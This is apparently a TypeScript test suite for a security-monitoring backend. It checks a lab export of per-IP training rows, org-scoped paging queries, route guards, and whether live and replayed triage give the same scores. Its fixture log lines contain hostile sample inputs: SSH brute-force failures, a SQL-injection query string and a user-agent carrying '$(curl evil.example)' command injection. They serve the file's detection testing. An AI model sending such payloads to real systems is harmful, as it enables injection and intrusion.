import "reflect-metadata";
import { describe, expect, it } from "bun:test";

import {
  type LabTrainingEndLine,
  type LabTrainingLine,
  LabTrainingLineSchema,
  type LabTrainingRowLine,
} from "@cyberledger/contracts";
import { BadRequestException, type ExecutionContext, RequestMethod } from "@nestjs/common";
import { GUARDS_METADATA, METHOD_METADATA, PATH_METADATA } from "@nestjs/common/constants.js";
import { createLocalJWKSet } from "jose";

import { generatePersonalToken } from "../auth/api-key.crypto.js";
import type { AuthenticatedRequest, VerifiedUserAuth } from "../auth/auth.types.js";
import { NeonAuthGuard } from "../auth/neon-auth.guard.js";
import { deriveNeonIssuers, NeonJwksVerifier } from "../auth/neon-jwks.verifier.js";
import type { OrgMembershipService } from "../auth/org-membership.service.js";
import { AiTriageService } from "../correlation/ai-triage.service.js";
import { scoreProfileHeuristic } from "../correlation/fallback-scorer.js";
import { groupEventsByIp, IpProfileReplayStore } from "../correlation/ip-profile-window.js";
import type { IpProfileService } from "../correlation/ip-profile.service.js";
import type { IpProfile } from "../correlation/ip-profile.types.js";
import type { CombinedAssessment } from "../correlation/model-score.js";
import { buildFeatureRow, FEATURE_NAMES } from "../correlation/profile-features.js";
import { createTestDatabaseService } from "../database/test-bun-sql.js";
import type { HostsService } from "../hosts/hosts.service.js";
import type { IncidentsService } from "../incidents/incidents.service.js";
import { IngestProcessorService } from "../ingest/ingest-processor.service.js";
import type { NormalizedEventFields } from "../ingest/normalizer/parsers.js";
import { LogsService } from "../logs/logs.service.js";
import { PersonalTokensService } from "../personal-tokens/personal-tokens.service.js";
import type { RealtimeBusService } from "../realtime/realtime-bus.service.js";
import type { SettingsService } from "../settings/settings.service.js";
import type { MitigationsService } from "../soar/mitigations.service.js";
import { LAB_REPLAY_WARMUP_MS, LabTrainingService } from "./lab-training.service.js";
import { LabController } from "./lab.controller.js";

const ORG_ID = "22222222-2222-4222-8222-222222222222";
const OTHER_ORG = "44444444-4444-4444-8444-444444444444";
const USER_ID = "11111111-1111-4111-8111-111111111111";
const HOST_A = "019a4f30-7c1b-7000-8000-00000000000a";
const HOST_B = "019a4f30-7c1b-7000-8000-00000000000b";
const ATTACKER = "192.168.56.101";
const PERSONA = "192.168.56.20";
const MINUTE = 60_000;
const T0 = Date.parse("2026-12-19T10:00:00.000Z");
const SINCE = "2026-12-19T11:00:00Z";
const UNTIL = "2026-12-19T14:00:00Z";

/** `ingested_at` as Postgres renders it for the batch key: UTC with microseconds. */
function key(ms: number, micros = 0): string {
  return new Date(ms).toISOString().replace("Z", `${String(micros).padStart(3, "0")}Z`);
}

interface StoredBatch {
  readonly key: string;
  readonly hostId: string | null;
  readonly events: NormalizedEventFields[];
}

function event(
  atMs: number,
  overrides: Partial<NormalizedEventFields> = {},
): NormalizedEventFields {
  return {
    timestamp: new Date(atMs),
    sourceLayer: "linux_auth",
    serviceName: "sshd",
    srcIp: ATTACKER,
    srcPort: 50_000,
    dstIp: null,
    dstPort: 22,
    username: "root",
    httpMethod: null,
    endpoint: null,
    statusCode: null,
    action: "ssh_login",
    outcome: "failure",
    severityInitial: "medium",
    rawMessage: "Failed password for root",
    rawData: null,
    ...overrides,
  };
}

let idCounter = 0;
/**
 * The batches as `normalized_logs` rows in `(ingested_at, id)` order, as the replay query's
 * tuples: every column but `raw_data`, then `ingestedAtKey`, then `inRange`.
 */
function toTuples(batches: readonly StoredBatch[], since: string): unknown[][] {
  const sinceMs = Date.parse(since);
  return batches.flatMap((batch) =>
    batch.events.map((e) => {
      idCounter += 1;
      const ingestedAt = new Date(Date.parse(batch.key));
      return [
        `019a4f30-7c1b-7000-8000-${String(idCounter).padStart(12, "0")}`,
        ORG_ID,
        batch.hostId,
        null,
        e.timestamp,
        ingestedAt,
        e.sourceLayer,
        e.serviceName,
        e.srcIp,
        e.srcPort,
        e.dstIp,
        e.dstPort,
        e.username,
        e.httpMethod,
        e.endpoint,
        e.statusCode,
        e.action,
        e.outcome,
        e.severityInitial,
        e.rawMessage,
        batch.key,
        ingestedAt.getTime() >= sinceMs,
      ];
    }),
  );
}

interface RecordedQuery {
  readonly text: string;
  readonly values: unknown[];
}

/** Serves the scripted rows one `pageSize` page per query, recording each query. */
function createHarness(batches: readonly StoredBatch[], since = SINCE, pageSize = 4) {
  const tuples = toTuples(batches, since);
  const queries: RecordedQuery[] = [];
  const database = createTestDatabaseService((text, values) => {
    const page = tuples.slice(queries.length * pageSize, (queries.length + 1) * pageSize);
    queries.push({ text, values });
    return page;
  });
  const logs = new LogsService(database);
  const service = new LabTrainingService(logs);
  /** Replays with the harness's page size, so every page boundary is exercised. */
  const stream = (
    range: { since: string; until: string },
    options: Parameters<LabTrainingService["streamTrainingRows"]>[2] = {},
  ) => service.streamTrainingRows(ORG_ID, range, { pageSize, ...options });
  return { service, stream, queries, tuples, pageSize };
}

async function collect(stream: AsyncIterable<LabTrainingLine>): Promise<LabTrainingLine[]> {
  const lines: LabTrainingLine[] = [];
  for await (const line of stream) {
    expect(LabTrainingLineSchema.safeParse(JSON.parse(JSON.stringify(line))).success).toBe(true);
    lines.push(line);
  }
  return lines;
}

const rowsOf = (lines: readonly LabTrainingLine[]) =>
  lines.filter((line): line is LabTrainingRowLine => line.type === "row");
const endOf = (lines: readonly LabTrainingLine[]) => lines.at(-1) as LabTrainingEndLine;

/**
 * What live triage would have seen: the same batches through the replay store, which #55
 * proved equal to the Redis-backed `IpProfileService`, snapshotting each IP a batch touched.
 */
function expectedLiveRows(batches: readonly StoredBatch[], since: string): LabTrainingRowLine[] {
  const store = new IpProfileReplayStore();
  const rows: LabTrainingRowLine[] = [];
  for (const batch of batches) {
    const nowMs = Date.parse(batch.key);
    const profiles = store.recordBatch(ORG_ID, batch.hostId ?? "deleted-host", batch.events, nowMs);
    if (nowMs < Date.parse(since)) continue;
    const byIp = groupEventsByIp(batch.events);
    for (const [ip, profile] of profiles) {
      rows.push({
        type: "row",
        ip,
        ts: batch.key,
        hostId: batch.hostId,
        ruleScore: scoreProfileHeuristic(profile, byIp.get(ip) ?? []).riskScore,
        features: buildFeatureRow(profile),
      });
    }
  }
  return rows;
}

/** Deterministic mixed traffic: an SSH brute force, a web scan and a normal persona. */
function scenario(): StoredBatch[] {
  let seed = 7;
  const rand = (n: number) => {
    seed = (seed * 1_103_515_245 + 12_345) % 2_147_483_648;
    return seed % n;
  };
  const batches: StoredBatch[] = [];
  for (let minute = 0; minute < 240; minute += 1 + rand(6)) {
    const nowMs = T0 + minute * MINUTE + rand(1000);
    const events = Array.from({ length: 1 + rand(5) }, () => {
      const at = nowMs - rand(90) * 1000;
      const kind = rand(3);
      if (kind === 0) return event(at, { username: `user${rand(8)}` });
      if (kind === 1)
        return event(at, {
          sourceLayer: "nginx",
          serviceName: "nginx",
          srcIp: rand(2) === 0 ? ATTACKER : "203.0.113.9",
          dstPort: 80,
          username: null,
          httpMethod: "GET",
          endpoint: `/p/${rand(30)}`,
          statusCode: [200, 404, 403, 500][rand(4)] ?? 200,
          action: "http_request",
          outcome: "failure",
          rawMessage: "GET",
        });
      return event(at, {
        srcIp: PERSONA,
        action: "ssh_login",
        outcome: "success",
        rawMessage: "Accepted publickey",
      });
    });
    batches.push({ key: key(nowMs, rand(999)), hostId: rand(4) === 0 ? HOST_B : HOST_A, events });
  }
  return batches;
}

describe("LabTrainingService replay", () => {
  it("emits exactly the snapshots live triage would have produced, in ingest order", async () => {
    const batches = scenario();
    const { service, queries, pageSize } = createHarness(batches);

    const lines = await collect(
      service.streamTrainingRows(ORG_ID, { since: SINCE, until: UNTIL }, { pageSize }),
    );

    expect(lines[0]).toEqual({
      type: "meta",
      features: [...FEATURE_NAMES],
      since: SINCE,
      until: UNTIL,
      warmupFrom: new Date(Date.parse(SINCE) - LAB_REPLAY_WARMUP_MS).toISOString(),
      ruleScorer: "typescript_fallback_heuristic",
    });
    const expected = expectedLiveRows(batches, SINCE);
    expect(expected.length).toBeGreaterThan(50);
    expect(rowsOf(lines)).toEqual(expected);
    // Warm-up batches fill the window: the first in-range attacker snapshot already counts
    // events ingested before `since`.
    const inRangeBatches = batches.filter((b) => Date.parse(b.key) >= Date.parse(SINCE));
    expect(endOf(lines)).toEqual({
      type: "end",
      complete: true,
      resumeSince: null,
      rows: expected.length,
      batches: inRangeBatches.length,
      events: inRangeBatches.reduce((sum, b) => sum + b.events.length, 0),
    });
    expect(queries.length).toBeGreaterThan(10);
  });

  it("issues org-scoped keyset queries in (ingested_at, id) order with a 65-minute warm-up", async () => {
    const batches = scenario().slice(0, 6);
    const { service, queries, tuples, pageSize } = createHarness(batches);

    await collect(service.streamTrainingRows(ORG_ID, { since: SINCE, until: UNTIL }, { pageSize }));

    const first = queries[0];
    expect(first?.text).toContain('"normalized_logs"."organization_id" = $');
    expect(first?.text).toContain(
      'order by "normalized_logs"."ingested_at" asc, "normalized_logs"."id" asc',
    );
    expect(first?.text).toContain(`'YYYY-MM-DD"T"HH24:MI:SS.US"Z"'`);
    expect(first?.text).not.toContain('"raw_data"');
    expect(first?.values).toEqual([SINCE, ORG_ID, SINCE, LAB_REPLAY_WARMUP_MS, UNTIL, pageSize]);
    // Each next page continues strictly after the previous page's last (ingested_at, id).
    const second = queries[1];
    const lastOfFirstPage = tuples[pageSize - 1] ?? [];
    expect(second?.text).toContain(
      '("normalized_logs"."ingested_at", "normalized_logs"."id") > ($6::timestamptz, $7::uuid)',
    );
    expect(second?.values.slice(5, 7)).toEqual([lastOfFirstPage[20], lastOfFirstPage[0]]);
    // A short page ends the scan.
    expect(queries).toHaveLength(Math.floor(tuples.length / pageSize) + 1);
  });

  it("groups rows by exact ingested_at and host, even across pages and inside one millisecond", async () => {
    const at = T0 + 70 * MINUTE;
    const batches: StoredBatch[] = [
      // One batch of 6 rows spans two pages of 4: it is still one batch.
      { key: key(at), hostId: HOST_A, events: Array.from({ length: 6 }, () => event(at)) },
      // Same millisecond, different microsecond: a second batch.
      { key: key(at, 5), hostId: HOST_A, events: [event(at)] },
      // Same ingested_at on another host: a separate batch, so a second snapshot.
      { key: key(at, 5), hostId: HOST_B, events: [event(at)] },
    ];
    const { stream } = createHarness(batches);

    const rows = rowsOf(await collect(stream({ since: SINCE, until: UNTIL })));

    expect(rows.map((row) => [row.ts, row.hostId, row.features.total_events])).toEqual([
      [key(at), HOST_A, 6],
      [key(at, 5), HOST_A, 7],
      [key(at, 5), HOST_B, 8],
    ]);
    expect(rows.map((row) => row.features.distinct_hosts)).toEqual([1, 1, 2]);
    // 5-14 SSH failures score 34, plus 5 for trying root.
    expect(rows.map((row) => row.ruleScore)).toEqual([39, 39, 39]);
  });

  it("emits one snapshot per IP touched, never for warm-up batches", async () => {
    const batches: StoredBatch[] = [
      { key: key(T0 + 10 * MINUTE), hostId: HOST_A, events: [event(T0 + 10 * MINUTE)] },
      {
        key: key(T0 + 62 * MINUTE),
        hostId: HOST_A,
        events: [
          event(T0 + 61 * MINUTE),
          event(T0 + 62 * MINUTE, { srcIp: PERSONA, outcome: "success" }),
          event(T0 + 62 * MINUTE, { srcIp: null }),
        ],
      },
    ];
    const { stream } = createHarness(batches);

    const lines = await collect(stream({ since: SINCE, until: UNTIL }));

    expect(rowsOf(lines).map((row) => [row.ip, row.features.total_events])).toEqual([
      // The warm-up event at 10:10 is still inside the attacker's window at 11:02.
      [ATTACKER, 2],
      [PERSONA, 1],
    ]);
    expect(endOf(lines)).toMatchObject({ batches: 1, events: 3, rows: 2 });
  });

  it("stops at a batch boundary when out of time and resumes to the same rows", async () => {
    const batches = scenario();
    const full = rowsOf(
      await collect(createHarness(batches).stream({ since: SINCE, until: UNTIL })),
    );

    let clock = 0;
    const tick = () => (clock += 1_000);
    const firstRun = await collect(
      createHarness(batches).stream(
        { since: SINCE, until: UNTIL },
        { timeBudgetMs: 20_000, now: tick },
      ),
    );
    const end = endOf(firstRun);
    expect(end.complete).toBe(false);
    expect(end.resumeSince).not.toBeNull();
    const resumeSince = end.resumeSince ?? "";
    expect(rowsOf(firstRun).every((row) => row.ts < resumeSince)).toBe(true);

    const secondRun = await collect(
      createHarness(batches, resumeSince).stream({ since: resumeSince, until: UNTIL }),
    );
    expect(endOf(secondRun).complete).toBe(true);
    expect([...rowsOf(firstRun), ...rowsOf(secondRun)]).toEqual(full);
  });

  it("prunes IPs whose windows expired, so memory tracks only recently active IPs", () => {
    const store = new IpProfileReplayStore();
    for (let i = 0; i < 50; i += 1) {
      store.recordBatch(ORG_ID, HOST_A, [event(T0, { srcIp: `10.0.0.${i}` })], T0);
    }
    expect(store.trackedIps).toBe(50);
    store.pruneExpired(T0 + 30 * MINUTE);
    expect(store.trackedIps).toBe(50);
    store.pruneExpired(T0 + 75 * MINUTE);
    expect(store.trackedIps).toBe(0);
  });
});

describe("LabController", () => {
  const analyst: VerifiedUserAuth = {
    userId: USER_ID,
    email: null,
    organizationId: ORG_ID,
    role: "member",
  };

  async function readBody(file: ReturnType<LabController["trainingRows"]>): Promise<string> {
    let text = "";
    for await (const chunk of file.getStream()) text += String(chunk);
    return text;
  }

  it("streams NDJSON lines for the caller's organization only", async () => {
    const at = T0 + 70 * MINUTE;
    const { service, queries } = createHarness([
      { key: key(at), hostId: HOST_A, events: [event(at)] },
    ]);
    const controller = new LabController(service);

    const file = controller.trainingRows(analyst, { since: SINCE, until: UNTIL });
    expect(file.getHeaders().type).toBe("application/x-ndjson; charset=utf-8");
    const lines = (await readBody(file))
      .trimEnd()
      .split("\n")
      .map((line) => JSON.parse(line) as LabTrainingLine);

    expect(lines.map((line) => line.type)).toEqual(["meta", "row", "end"]);
    expect(queries[0]?.values).toContain(ORG_ID);
    expect(queries[0]?.values).not.toContain(OTHER_ORG);
  });

  it("defaults until to now and rejects bad or oversized ranges before streaming", () => {
    const { service, queries } = createHarness([]);
    const controller = new LabController(service);

    for (const query of [
      {},
      { since: "yesterday" },
      { since: "2026-12-19 10:00" },
      { since: "2026-12-19T12:00:00Z", until: "2026-12-19T11:00:00Z" },
      { since: "2026-12-01T00:00:00Z", until: "2026-12-16T00:00:01Z" },
      { since: "2999-01-01T00:00:00Z" },
    ]) {
      expect(() => controller.trainingRows(analyst, query)).toThrow(BadRequestException);
    }
    expect(queries).toHaveLength(0);
    expect(() =>
      controller.trainingRows(analyst, {
        since: "2026-12-01T00:00:00.123456+02:00",
        until: "2026-12-15T00:00:00+02:00",
      }),
    ).not.toThrow();
  });

  it("is a guarded GET route, so read-scoped personal tokens may call it", async () => {
    const handler = Object.getOwnPropertyDescriptor(LabController.prototype, "trainingRows")
      ?.value as object;
    expect(Reflect.getMetadata(METHOD_METADATA, handler)).toBe(RequestMethod.GET);
    expect(Reflect.getMetadata(PATH_METADATA, LabController)).toBe("api/v1/lab");
    expect(Reflect.getMetadata(PATH_METADATA, handler)).toBe("training-rows");
    expect(Reflect.getMetadata(GUARDS_METADATA, LabController)).toEqual([NeonAuthGuard]);

    // The real guard with a read-scoped token on this route's method.
    const readToken = generatePersonalToken();
    const tokens = new PersonalTokensService(
      createTestDatabaseService((text, values) =>
        text.includes('set "last_used_at" = NOW()') && values[0] === readToken.tokenHash
          ? [["00000000-0000-4000-8000-0000000000aa", USER_ID, ORG_ID, "read", null]]
          : [],
      ),
    );
    const guard = new NeonAuthGuard(
      NeonJwksVerifier.fromKeySet(
        createLocalJWKSet({ keys: [] }),
        deriveNeonIssuers("https://ep-test.neonauth.example/neondb/auth"),
      ),
      {
        findMembership: () => Promise.resolve({ organizationId: ORG_ID, role: "member" }),
        listMemberships: () => Promise.resolve([{ organizationId: ORG_ID, role: "member" }]),
      } as unknown as OrgMembershipService,
      tokens,
    );
    const request: AuthenticatedRequest = {
      method: "GET",
      headers: { authorization: `Bearer ${readToken.rawToken}` },
    };
    const context = {
      switchToHttp: () => ({ getRequest: () => request }),
    } as unknown as ExecutionContext;

    expect(await guard.canActivate(context)).toBe(true);
    expect(request.cyberledgerUser?.organizationId).toBe(ORG_ID);
    expect(request.cyberledgerUser?.credential).toMatchObject({ scope: "read" });
  });
});

/** Raw log lines of a mixed hour, one array per agent upload. */
function rawUploads(): string[][] {
  const nginx = (ip: string, path: string, status: number, userAgent = "Mozilla/5.0") =>
    `${ip} - - [19/Dec/2026:11:00:00 +0000] "GET ${path} HTTP/1.1" ${status} 12 "-" "${userAgent}"`;
  const sshd = (ip: string, text: string) =>
    `Dec 19 11:00:00 victim sshd[1]: ${text} from ${ip} port 40000 ssh2`;
  const scan = Array.from({ length: 90 }, (_, i) => nginx(ATTACKER, `/dir${i}`, 404));
  return [
    [nginx(PERSONA, "/", 200), sshd(PERSONA, "Accepted publickey for alice")],
    [nginx(ATTACKER, "/login?u=%27%20or%20%27", 200), nginx(PERSONA, "/api/items?page=2", 200)],
    // The probe is early in a large batch, past the 50 events sent to the AI service.
    [nginx(ATTACKER, "/wp-login.php", 404), ...scan],
    [nginx(ATTACKER, "/dir1", 404)],
    [nginx(ATTACKER, "/", 200, "$(curl evil.example)")],
    Array.from({ length: 6 }, () => sshd(ATTACKER, "Failed password for root")),
    [sshd(ATTACKER, "Accepted password for root")],
  ];
}

describe.serial("live triage and lab export", () => {
  it.each(["answers with its own score", "is down"])(
    "give the same rule score for the same log lines when the AI service %s",
    async (ai) => {
      const prevUrl = process.env.AI_SERVICE_URL;
      const prevFetch = globalThis.fetch;
      process.env.AI_SERVICE_URL = "http://ai.internal:8000";
      globalThis.fetch = (() =>
        ai === "is down"
          ? Promise.reject(new Error("connection refused"))
          : Promise.resolve(
              Response.json({
                risk_score: 1,
                severity: "low",
                title: "Explained",
                model: { score: 1, threshold: 0.95, threshold_high: 0.99 },
              }),
            )) as unknown as typeof fetch;

      const live: { ip: string; ts: string; ruleScore: number }[] = [];
      const stored: StoredBatch[] = [];
      const store = new IpProfileReplayStore();
      let nowMs = Date.parse(SINCE);

      class RecordingTriage extends AiTriageService {
        override async analyzeIp(
          ...args: [string, string, IpProfile, readonly NormalizedEventFields[]]
        ): Promise<CombinedAssessment> {
          const assessment = await super.analyzeIp(...args);
          live.push({ ip: args[1], ts: key(nowMs), ruleScore: assessment.ruleScore });
          return assessment;
        }
      }
      const processor = new IngestProcessorService(
        {
          get: () => Promise.resolve({ customFieldMappings: {}, noiseFilterEnabled: false }),
        } as unknown as SettingsService,
        { upsertFromIngest: () => Promise.resolve(HOST_A) } as unknown as HostsService,
        {
          insertBatch: (rows: NormalizedEventFields[]) => {
            stored.push({ key: key(nowMs), hostId: HOST_A, events: rows });
            return Promise.resolve([]);
          },
        } as unknown as LogsService,
        // Proven equal to the Redis-backed service in ip-profile.service.test.ts.
        {
          recordBatchEvents: (org: string, host: string, events: NormalizedEventFields[]) =>
            Promise.resolve(store.recordBatch(org, host, events, nowMs)),
        } as unknown as IpProfileService,
        new RecordingTriage(),
        {
          correlateAndUpsertIncident: () => Promise.resolve({ incident: { id: "incident" } }),
        } as unknown as IncidentsService,
        {} as MitigationsService,
        {} as RealtimeBusService,
      );

      try {
        for (const lines of rawUploads()) {
          nowMs += MINUTE;
          await processor.processBatch({
            organizationId: ORG_ID,
            apiKeyId: USER_ID,
            receivedAt: new Date(nowMs).toISOString(),
            hostKey: "victim",
            hostname: "victim",
            hostIp: null,
            osInfo: null,
            agentVersion: null,
            events: lines.map((message) => ({
              sourceLayer: message.includes("sshd[") ? ("linux_auth" as const) : ("nginx" as const),
              serviceName: null,
              timestamp: new Date(nowMs).toISOString(),
              message,
              rawData: null,
            })),
          });
        }
      } finally {
        globalThis.fetch = prevFetch;
        if (prevUrl === undefined) {
          delete process.env.AI_SERVICE_URL;
        } else {
          process.env.AI_SERVICE_URL = prevUrl;
        }
      }

      const { stream } = createHarness(stored, SINCE, 50);
      const lab = rowsOf(await collect(stream({ since: SINCE, until: UNTIL })));

      expect(lab.map(({ ip, ts, ruleScore }) => ({ ip, ts, ruleScore }))).toEqual(live);
      expect(live.filter((row) => row.ip === ATTACKER).map((row) => row.ruleScore)).toEqual([
        36, 80, 60, 66, 100, 100,
      ]);
      expect(live.filter((row) => row.ip === PERSONA).map((row) => row.ruleScore)).toEqual([
        14, 14,
      ]);
    },
  );
});
